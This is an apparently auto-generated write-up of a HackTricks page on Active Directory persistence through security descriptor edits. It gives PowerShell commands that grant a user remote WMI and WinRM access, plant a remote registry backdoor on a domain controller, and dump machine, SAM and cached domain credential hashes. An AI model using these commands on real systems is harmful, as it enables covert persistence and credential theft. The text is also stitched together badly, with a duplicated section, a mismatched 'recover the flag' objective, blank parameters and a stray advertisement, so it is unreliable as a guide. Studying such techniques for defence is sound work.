# Security Descriptors

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E14F7CD839AF6650`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/security-descriptors.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/security-descriptors.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

From the docs: Security Descriptor Definition Language (SDDL) defines the format which is used to describe a security descriptor. SDDL uses ACE strings for DACL and SACL: ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid; The security descriptors are used to store the permissions an object has over an object. If you can just make a little change in the security descriptor of an object, you can obtain very interesting privileges over that object without needing to be member of a privileged group. Then, this persistence technique is based on the ability to win every privilege needed against certain objects, to be able to perform a task that usually requires admin privileges

## Concept

From the docs: Security Descriptor Definition Language (SDDL) defines the format which is used to describe a security descriptor. SDDL uses ACE strings for DACL and SACL: ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid; The security descriptors are used to store the permissions an object has over an object. If you can just make a little change in the security descriptor of an object, you can obtain very interesting privileges over that object without needing to be member of a privileged group. Then, this persistence technique is based on the ability to win every privilege needed against certain objects, to be able to perform a task that usually requires admin privileges

## Objective

Reproduce the documented solution for Security Descriptors and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Access to WMI
- Access to WinRM
- Remote access to hashes

## Tools

strings

## Phases

### analysis: Access to WMI

You can give a user access to execute remotely WMI using this:

```bash
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc –namespace 'root\cimv2' -Verbose
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc–namespace 'root\cimv2' -Remove -Verbose #Remove
```

### analysis: Access to WinRM

Give access to winrm PS console to a user using this:

```bash
Set-RemotePSRemoting -UserName student1 -ComputerName  -Verbose
Set-RemotePSRemoting -UserName student1 -ComputerName  -Remove #Remove
```

### analysis: Remote access to hashes

Access the registry and dump hashes creating a Reg backdoor using DAMP, so you can at any moment retrieve the hash of the computer, the SAM and any cached AD credential in the computer. So, it's very useful to give this permission to a regular user against a Domain Controller computer: Check Silver Tickets to learn how you could use the hash of the computer account of a Domain Controller. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support Hack

```bash
# allows for the remote retrieval of a system's machine and local account hashes, as well as its domain cached credentials.
Add-RemoteRegBackdoor -ComputerName  -Trustee student1 -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local machine account hash for the specified machine.
Get-RemoteMachineAccountHash -ComputerName  -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local SAM account hashes for the specified machine.
Get-RemoteLocalAccountHash -ComputerName  -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the domain cached credentials for the specified machine.
Get-RemoteCachedCredential -ComputerName  -Verbose
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/security-descriptors.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/security-descriptors.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
